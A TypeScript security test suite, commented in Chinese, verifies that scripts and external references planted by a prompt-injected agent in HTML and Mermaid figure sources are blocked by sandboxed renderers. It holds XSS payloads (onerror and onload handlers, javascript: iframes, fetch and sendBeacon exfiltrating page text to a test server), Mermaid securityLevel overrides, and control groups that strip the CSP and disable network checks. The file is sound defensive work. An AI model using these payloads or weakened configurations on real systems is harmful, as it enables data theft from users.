// 配图源文件中的提示注入（路线图第 8 步 8.10d5c）：被注入的 Agent 在工作区的配图源文件（图片/*.html、图片/*.mmd）中植入脚本与外部引用，
// 再经写作阶段开放的 render-html-image / render-mermaid-image 提交。这里走与任务相同的路径——执行函数（createRenderSectionImagesExecutor）
// 读取任务文件与源码、经 createContentImageServices 在真实的 render-html / render-mermaid 沙箱（CI 中为 gVisor）中转图、写回工作区并回填
// 正文——只把入库换成替身（不需要数据库与对象存储），断言：
// - HTML：7 种脚本执行方式不执行（脚本生效时正文变成 5px 的字，布局检查报告“字号过小”；生产中没有）；脚本中的外传请求（fetch、
//   new Image、sendBeacon）与外部引用（样式表、@import、字体、CSS url()、img、iframe）都不发出——断网的沙箱与去掉断网（接到网桥、能连到
//   测试服务器）的沙箱中，测试服务器都收不到任何请求；
// - Mermaid：改安全级别的指令、click 回调、标签中的 HTML / 脚本（含外传请求）、themeCSS / fontFamily 中的外部引用、img 形状都不执行、
//   不发请求（同样在断网与去掉断网的沙箱中）；
// - 转图结果只经入库替身交出 PNG，工作区中的正文引用换成程序写入的 图片/<UUID>.png。
// 对照组（证明样本有效，不是“本来就不会发生”）：
// - HTML：同一镜像中的同一渲染代码，只把浏览器上下文改为允许 JavaScript 时，7 种脚本都生效（字号过小）；在去掉断网的沙箱中用测试自己
//   的上下文（不离线、不中止请求、关闭 Chromium 的本地网络访问检查、允许 JavaScript）打开同样的源码时，测试服务器收到每一个外部引用与
//   外传请求；
// - Mermaid：在去掉断网的沙箱中用测试改写出的放宽页面（只保留 Mermaid 默认锁定的设置、去掉 CSP、上下文不离线
//   并放行外部请求，与 renderMermaid.test.ts 的 D 对照组相同）渲染同样的源码时，测试服务器收到外部引用的请求；标签中的外传脚本由
//   Mermaid 按纯文本处理，对照组把同一段 HTML 直接放进该页面时执行并外传。
// 生产入口与执行函数都没有任何放宽的选项：对照组只能在测试中由镜像内的模块自行组装。
import { randomUUID } from 'node:crypto';
import { createServer, type Server } from 'node:http';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { isAgentReadablePath, type AgentWorkspaceFile } from '../../../src/agent/execution.ts';
import type { SandboxDriver } from '../../../src/sandbox/driver.ts';
import {
  createContentImageAssets,
  createContentImageServices,
  createRenderSectionImagesExecutor,
  type ContentImageServices,
  type RenderedSource,
} from '../../../src/technicalPlan/contentSectionImageRender.ts';
import { taskFilePath } from '../../../src/technicalPlan/contentWriting.ts';
import { sandboxEnv } from './env.ts';
import { bridgeGateway, createIsolationHarness } from './isolationSuite.ts';

const htmlHarness = createIsolationHarness('render-html', sandboxEnv.exportImage ?? '');
const mermaidHarness = createIsolationHarness('render-mermaid', sandboxEnv.mermaidImage ?? '');
const SECTION = { id: 'section-1', file: '正文/section-1.html' };
const SMALL_FONT = /^文字字号过小：p 为 5px/;
const ASSET_REF = /^图片\/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}\.png$/;
/** 对照组关闭的 Chromium 本地网络访问检查（测试服务器在网桥的私有地址上；与 renderMermaid.test.ts 的对照组相同）。 */
const OPEN_NETWORK_ARGS = ['--disable-features=LocalNetworkAccessChecks,BlockInsecurePrivateNetworkRequests,PrivateNetworkAccessSendPreflights'];

/** 脚本生效时把正文换成 5px 的字（与 renderHtml.test.ts 相同；脚本中不含 `<`）。 */
const PWNED = "var p=document.createElement('p');p.style.fontSize='5px';p.textContent='pwned';document.body.replaceChildren(p)";
const HTML_SCRIPT_SAMPLES: Record<string, string> = {
  'script-tag': `<p style="font-size:30px">原文</p><script>${PWNED}</script>`,
  'img-onerror': `<p style="font-size:30px">原文</p><img src="x" onerror="${PWNED}">`,
  'body-onload': `<html><body onload="${PWNED}"><p style="font-size:30px">原文</p></body></html>`,
  'svg-onload': `<p style="font-size:30px">原文</p><svg width="10" height="10" onload="${PWNED}"></svg>`,
  'svg-script': `<p style="font-size:30px">原文</p><svg width="10" height="10"><script>${PWNED}</script></svg>`,
  'javascript-iframe': `<p style="font-size:30px">原文</p><iframe src="javascript:with(parent){${PWNED}}"></iframe>`,
  'object-onerror': `<p style="font-size:30px">原文</p><object data="missing.bin" onerror="${PWNED}"></object>`,
};
/** 外部引用与脚本中的外传请求：每一种都请求测试服务器上的不同路径。 */
const htmlExternalSamples = (base: string): Record<string, string> => ({
  'external-refs':
    `<link rel="stylesheet" href="${base}/link.css"><style>@import "${base}/import.css";@font-face{font-family:x;src:url(${base}/font.woff)}div{font-family:x}</style>` +
    `<div style="font-size:30px;background:url(${base}/bg.png)">外部引用</div><img src="${base}/img.png"><iframe src="${base}/frame.html"></iframe>`,
  'script-fetch': `<p style="font-size:30px">原文</p><script>fetch('${base}/script-fetch?d='+encodeURIComponent(document.body.innerText))</script>`,
  'script-image': `<p style="font-size:30px">原文</p><img src="data:image/png;base64,AAAA" onerror="new Image().src='${base}/script-image'">`,
  'script-beacon': `<p style="font-size:30px">原文</p><svg onload="navigator.sendBeacon('${base}/script-beacon','x')"></svg>`,
});
const HTML_EXTERNAL_PATHS = ['/link.css', '/import.css', '/font.woff', '/bg.png', '/img.png', '/frame.html', '/script-fetch', '/script-image', '/script-beacon'];

/** Mermaid 标签中的外传脚本（作为 HTML 直接放进页面时会执行并请求测试服务器）。 */
const labelExfil = (base: string) => `<img src=data:,x onerror=fetch(\`${base}/label-onerror-fetch\`)>`;
/** Mermaid：标签中的 HTML / 脚本与外传请求、改安全级别的指令、click 回调、外部样式与图片。 */
const mermaidSamples = (base: string): Record<string, string> => ({
  'label-onerror-fetch': `flowchart TD\n  A["${labelExfil(base)}"] --> B`,
  // click 的参数中不能有括号（Mermaid 的 call 语法），与 renderMermaid.test.ts 的 A / B 样本同形；脚本是否执行由那里的标记断言。
  'init-loose-click': `%%{init: {"securityLevel": "loose", "secure": []}}%%\nflowchart TD\n  A --> B\n  click A call eval("document.body.dataset.initLooseClick=1")`,
  'html-labels': `%%{init: {"htmlLabels": true, "flowchart": {"htmlLabels": true}}}%%\nflowchart TD\n  A["<b>粗</b><img src='${base}/html-labels.png'>"] --> B`,
  'theme-css': `%%{init: {"themeCSS": "@import url(${base}/theme-css-import.css); .node rect { fill: url(${base}/theme-css-fill.svg#p) }"}}%%\nflowchart TD\n  A --> B`,
  'font-family': `%%{init: {"fontFamily": "x;background:url(${base}/font-family.png)"}}%%\nflowchart TD\n  A --> B`,
  'img-shape': `flowchart TD\n  A@{ img: "${base}/img-shape.png", label: "图", pos: "t", w: 60, h: 60, constraint: "off" } --> B`,
});
/** 对照组中必须收到的请求：放宽的页面中外部引用被请求（与 renderMermaid.test.ts 的 D 对照组相同），标签中的脚本作为 HTML 放进页面时执行。 */
const MERMAID_CONTROL_PATHS = ['/html-labels.png', '/theme-css-', '/font-family.png', '/img-shape.png', '/label-onerror-fetch'];

/** Agent 写出的正文：每个源文件一个尚未生成图片的 figure（HTML 配图与 Mermaid 各自的生成方式）。 */
function sectionHtml(kind: 'html' | 'mermaid', count: number): string {
  const generation = kind === 'html' ? 'htmlImage' : 'mermaid';
  return [
    '<!-- app:block -->\n<p id="s_p001">本节说明实施流程。</p>',
    ...Array.from(
      { length: count },
      (_, index) =>
        `<!-- app:block -->\n<figure id="s_f${String(index + 1).padStart(3, '0')}" data-app-generation="${generation}" data-app-size="wide" data-app-fit="contain"><template data-app-role="prompt">流程</template><img alt="图${index + 1}"><figcaption>图 ${index + 1}</figcaption></figure>`,
    ),
  ].join('\n');
}

/** 替身工作区（与 contentSectionImageRender.test.ts 相同的读写语义）。 */
function memoryRun(files: Record<string, string>) {
  const store = new Map<string, Buffer>(Object.entries(files).map(([path, data]) => [path, Buffer.from(data, 'utf8')]));
  return {
    store,
    async readFiles(paths: readonly string[], limits: { maxFileBytes?: number; maxTotalBytes?: number } = {}): Promise<ReadonlyMap<string, AgentWorkspaceFile>> {
      for (const path of paths) if (!isAgentReadablePath(path)) throw new TypeError(`工作区文件的路径不合法：${path}`);
      let total = 0;
      const result = new Map<string, AgentWorkspaceFile>();
      for (const path of paths) {
        const data = store.get(path);
        if (!data) continue;
        const keep = data.length <= (limits.maxFileBytes ?? Infinity) && total + data.length <= (limits.maxTotalBytes ?? Infinity);
        if (keep) total += data.length;
        result.set(path, { size: data.length, data: keep ? data : null });
      }
      return result;
    },
    async writeFiles(list: readonly { path: string; data: Buffer }[]): Promise<void> {
      for (const file of list) store.set(file.path, file.data);
    },
  };
}

/**
 * 经执行函数提交 Agent 写出的源文件（与写作阶段的 render-html-image / render-mermaid-image 相同）：真实的转图沙箱，入库换成替身。
 * 返回执行函数的结果、每项转图的结果（按提交顺序）、入库替身收到的 PNG 与回填后的正文。
 */
async function submit(kind: 'html' | 'mermaid', sources: Record<string, string>, driver: SandboxDriver) {
  const names = Object.keys(sources);
  const ext = kind === 'html' ? 'html' : 'mmd';
  const files: Record<string, string> = {
    [SECTION.file]: sectionHtml(kind, names.length),
    [taskFilePath(kind === 'html' ? 'renderHtml' : 'renderMermaid')]: JSON.stringify({
      images: names.map((name, index) => ({
        image_id: `${SECTION.id}/s_f${String(index + 1).padStart(3, '0')}`,
        source_file: `图片/${name}.${ext}`,
        ...(kind === 'html' ? { frame_size: 'wide' } : {}),
      })),
    }),
    ...Object.fromEntries(names.map((name) => [`图片/${name}.${ext}`, sources[name]!])),
  };
  const run = memoryRun(files);
  const real = createContentImageServices(
    { jobId: randomUUID(), signal: new AbortController().signal, log: async () => {}, sandbox: driver, db: null as never, tenant: null as never, objectStore: null, projectId: null },
    { htmlImageOptimization: true },
  );
  const rendered: RenderedSource[] = [];
  const stored: Buffer[] = [];
  const services: ContentImageServices = {
    async render(renderKind, items) {
      const results = await real.render(renderKind, items);
      rendered.push(...results);
      return results;
    },
    async store(pngs) {
      stored.push(...pngs);
      return pngs.map((png) => ({ status: 'stored' as const, artifactId: randomUUID(), png, width: 1, height: 1 }));
    },
    load: async () => null,
  };
  const executor = createRenderSectionImagesExecutor({ run, targets: [SECTION], protection: { assertToolAllowed() {} }, assets: createContentImageAssets(), services, kind });
  const result = (await executor({ requestId: 'r', args: {}, signal: new AbortController().signal })) as { total: number; unresolved?: { image_id: string; status: string; error?: string }[] };
  return { result, rendered, stored, section: run.store.get(SECTION.file)!.toString('utf8') };
}

const PNG_SIGNATURE = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);

describe.runIf(sandboxEnv.exportImage && sandboxEnv.mermaidImage)('配图源文件中的提示注入（8.10d5c）', () => {
  let server: Server;
  let base = '';
  const requests: string[] = [];

  beforeAll(async () => {
    server = createServer((request, response) => {
      requests.push(request.url ?? '');
      response.end('x');
    });
    await new Promise<void>((resolve) => server.listen(0, '0.0.0.0', resolve));
    base = `http://${await bridgeGateway()}:${(server.address() as { port: number }).port}`;
  });
  afterAll(() => new Promise<void>((resolve) => server.close(() => resolve())));

  const bridged = (harness: typeof htmlHarness) =>
    harness.weakenedDriver((spec) => {
      spec.HostConfig.NetworkMode = 'bridge';
    });

  describe('render-html-image', () => {
    it('Agent 植入的脚本不执行、外部引用与外传请求不发出（断网与去掉断网的沙箱中都是如此）；转图照常完成并回填', { timeout: 300_000 }, async () => {
      requests.length = 0;
      const sources = { ...HTML_SCRIPT_SAMPLES, ...htmlExternalSamples(base) };
      for (const driver of [htmlHarness.driver, bridged(htmlHarness)]) {
        const { result, rendered, stored, section } = await submit('html', sources, driver);
        expect(result.total).toBe(Object.keys(sources).length);
        for (const [index, name] of Object.keys(sources).entries()) {
          const item = rendered[index]!;
          expect(item.status, name).toBe('rendered');
          if (item.status === 'rendered') expect((item.layoutIssues ?? []).filter((issue) => SMALL_FONT.test(issue)), name).toEqual([]);
        }
        // 交出的只有 PNG；工作区中的正文引用换成程序写入的图片。
        expect(stored.length).toBe(Object.keys(sources).length);
        for (const png of stored) expect(png.subarray(0, 8).equals(PNG_SIGNATURE)).toBe(true);
        const refs = [...section.matchAll(/data-app-asset-ref="([^"]+)"/g)].map((match) => match[1]!);
        expect(refs.length + (result.unresolved ?? []).filter((item) => item.status === 'needs_repair').length).toBe(Object.keys(sources).length);
        for (const ref of refs) expect(ref).toMatch(ASSET_REF);
      }
      expect(requests).toEqual([]);
    });

    it('对照组：允许 JavaScript 时 7 种脚本都生效；不离线、不中止请求时每一个外部引用与外传请求都到达测试服务器（样本有效）', { timeout: 300_000 }, async () => {
      const ref = await htmlHarness.createSandbox();
      const scripts = await htmlHarness.probe<Record<string, string[] | string>>(ref, htmlLayoutControl(HTML_SCRIPT_SAMPLES));
      for (const name of Object.keys(HTML_SCRIPT_SAMPLES)) {
        const issues = scripts[name];
        expect(Array.isArray(issues) && issues.some((issue) => SMALL_FONT.test(issue)), `${name}: ${JSON.stringify(issues)}`).toBe(true);
      }

      requests.length = 0;
      const weakened = bridged(htmlHarness);
      const open = await weakened.create('render-html', { jobId: randomUUID() });
      htmlHarness.track(open, weakened);
      await htmlHarness.probe(open, htmlOpenNetworkControl(htmlExternalSamples(base)), weakened);
      for (const path of HTML_EXTERNAL_PATHS) expect(requests.some((url) => url.startsWith(path)), `${path}: ${JSON.stringify(requests)}`).toBe(true);
    });
  });

  describe('render-mermaid-image', () => {
    it('Agent 植入的指令、click、标签 HTML 与外部引用不执行、不发请求（断网与去掉断网的沙箱中都是如此）；其余照常转图并回填', { timeout: 300_000 }, async () => {
      requests.length = 0;
      const sources = mermaidSamples(base);
      for (const driver of [mermaidHarness.driver, bridged(mermaidHarness)]) {
        const { result, rendered, stored, section } = await submit('mermaid', sources, driver);
        expect(result.total).toBe(Object.keys(sources).length);
        // img 形状的图片加载不到，Mermaid 报告无法解析（该项失败、交回 Agent）；其余照常转图（与 renderMermaid.test.ts 的 D 相同）。
        expect(Object.fromEntries(Object.keys(sources).map((name, index) => [name, rendered[index]!.status]))).toEqual({
          'label-onerror-fetch': 'rendered',
          'init-loose-click': 'rendered',
          'html-labels': 'rendered',
          'theme-css': 'rendered',
          'font-family': 'rendered',
          'img-shape': 'failed',
        });
        expect(result.unresolved?.map((item) => [item.image_id, item.status])).toEqual([[`${SECTION.id}/s_f006`, 'error']]);
        for (const png of stored) expect(png.subarray(0, 8).equals(PNG_SIGNATURE)).toBe(true);
        const refs = [...section.matchAll(/data-app-asset-ref="([^"]+)"/g)].map((match) => match[1]!);
        expect(refs).toHaveLength(5);
        for (const ref of refs) expect(ref).toMatch(ASSET_REF);
      }
      expect(requests).toEqual([]);
    });

    it('对照组：放宽的页面（只保留 Mermaid 默认锁定的设置、无 CSP）在不离线的沙箱中渲染同样的源码时外部引用到达测试服务器，标签中的脚本作为 HTML 放进页面时执行并外传（样本有效）', { timeout: 300_000 }, async () => {
      requests.length = 0;
      const weakened = bridged(mermaidHarness);
      const ref = await weakened.create('render-mermaid', { jobId: randomUUID() });
      mermaidHarness.track(ref, weakened);
      await mermaidHarness.probe(ref, mermaidOpenControl(mermaidSamples(base), labelExfil(base)), weakened);
      for (const path of MERMAID_CONTROL_PATHS) expect(requests.some((url) => url.startsWith(path)), `${path}: ${JSON.stringify(requests)}`).toBe(true);
    });
  });
});

/** HTML 对照组一：镜像中的同一渲染代码，只把浏览器上下文改为允许 JavaScript（生产入口不能这样调用），返回每张的布局问题。 */
function htmlLayoutControl(samples: Record<string, string>): string {
  return `
    (async () => {
      const { createRequire } = require('module');
      const req = createRequire('/opt/export/package.json');
      const { chromium } = req('playwright-core');
      const layout = req('/opt/export/desktop/electron/shared/htmlImageLayout.cjs');
      const { CHROMIUM_EXECUTABLE, LAUNCH_ARGS } = await import('/opt/export/render.mjs');
      const { renderHtmlImage } = await import('/opt/export/htmlImage.mjs');
      const browser = await chromium.launch({ executablePath: CHROMIUM_EXECUTABLE, headless: true, args: [...LAUNCH_ARGS], env: { HOME: '/tmp', TMPDIR: '/tmp', LANG: 'C.UTF-8' } });
      const samples = ${JSON.stringify(samples)};
      const out = {};
      for (const [name, html] of Object.entries(samples)) {
        try {
          out[name] = (await renderHtmlImage(browser, layout, { id: 'c', html, frameSize: 'wide', checkLayout: true }, { javaScriptEnabled: true })).layoutIssues;
        } catch (error) {
          out[name] = String(error && error.code);
        }
      }
      await browser.close();
      process.stdout.write(JSON.stringify(out));
    })().catch((error) => { console.error(error); process.exit(1); });`;
}

/** HTML 对照组二：测试自己的浏览器上下文（允许 JavaScript、不离线、不中止请求、关闭本地网络访问检查）直接打开源码。 */
function htmlOpenNetworkControl(samples: Record<string, string>): string {
  return `
    (async () => {
      const { createRequire } = require('module');
      const req = createRequire('/opt/export/package.json');
      const { chromium } = req('playwright-core');
      const { CHROMIUM_EXECUTABLE, LAUNCH_ARGS } = await import('/opt/export/render.mjs');
      const browser = await chromium.launch({ executablePath: CHROMIUM_EXECUTABLE, headless: true, args: [...LAUNCH_ARGS, ...${JSON.stringify(OPEN_NETWORK_ARGS)}], env: { HOME: '/tmp', TMPDIR: '/tmp', LANG: 'C.UTF-8' } });
      for (const html of Object.values(${JSON.stringify(samples)})) {
        const context = await browser.newContext({ javaScriptEnabled: true });
        const page = await context.newPage();
        await page.setContent(html, { waitUntil: 'load', timeout: 20000 }).catch(() => {});
        await page.waitForTimeout(1500);
        await context.close();
      }
      await browser.close();
      process.stdout.write('{}');
    })().catch((error) => { console.error(error); process.exit(1); });`;
}

/**
 * Mermaid 对照组：镜像中的 mermaidImage.mjs 与页面脚本，由测试改写为放宽的页面（与 renderMermaid.test.ts 的 D 对照组相同：只保留 Mermaid
 * 默认锁定的设置、去掉 CSP），上下文允许 JavaScript、不离线并放行外部请求；另把标签中的脚本作为 HTML 直接放进同一页面（不经 Mermaid）。
 */
function mermaidOpenControl(samples: Record<string, string>, rawHtml: string): string {
  return `
    (async () => {
      const { createRequire } = require('module');
      const { chromium } = createRequire('/opt/render-mermaid/package.json')('playwright-core');
      const m = await import('/opt/render-mermaid/mermaidImage.mjs');
      const assets = await m.loadPageAssets();
      let pageScript = assets.pageScript.toString('utf8');
      pageScript = pageScript.replace(/const SECURE_KEYS = \\[.*\\];/, "const SECURE_KEYS = ['secure', 'securityLevel', 'startOnLoad', 'maxTextSize', 'suppressErrorRendering', 'maxEdges'];");
      if (!pageScript.includes("'maxEdges'];")) throw new Error('page.js changed: SECURE_KEYS');
      const html = m.PAGE_HTML.replace(/\\s*<meta http-equiv="Content-Security-Policy"[^>]*>/, '');
      if (html.includes('Content-Security-Policy')) throw new Error('csp not removed');
      const browser = await chromium.launch({ executablePath: m.CHROMIUM_EXECUTABLE, headless: true, args: [...m.LAUNCH_ARGS, ...${JSON.stringify(OPEN_NETWORK_ARGS)}], env: { HOME: '/tmp', TMPDIR: '/tmp', LANG: 'C.UTF-8' } });
      const open = async (action) => {
        const context = await browser.newContext({ javaScriptEnabled: true, viewport: { width: m.RENDER_WIDTH, height: 1200 }, deviceScaleFactor: m.CAPTURE_SCALE });
        await context.route('**/*', (route) => {
          const url = route.request().url();
          if (url === m.PAGE_URL) return route.fulfill({ status: 200, headers: { 'content-type': 'text/html; charset=utf-8' }, body: html });
          if (url === m.MERMAID_SCRIPT_URL) return route.fulfill({ status: 200, contentType: 'text/javascript', body: assets.mermaidScript });
          if (url === m.PAGE_SCRIPT_URL) return route.fulfill({ status: 200, contentType: 'text/javascript', body: pageScript });
          return route.continue();
        });
        const page = await m.openMermaidPage(context, Date.now() + 20000);
        await action(page).catch(() => {});
        await page.waitForTimeout(1500);
        await context.close();
      };
      for (const code of Object.values(${JSON.stringify(samples)})) await open((page) => page.evaluate((text) => window.__zhibiaoMermaid.render(text), code));
      await open((page) => page.evaluate((text) => { document.getElementById('app-capture-root').innerHTML = text; }, ${JSON.stringify(rawHtml)}));
      await browser.close();
      process.stdout.write('{}');
    })().catch((error) => { console.error(error); process.exit(1); });`;
}
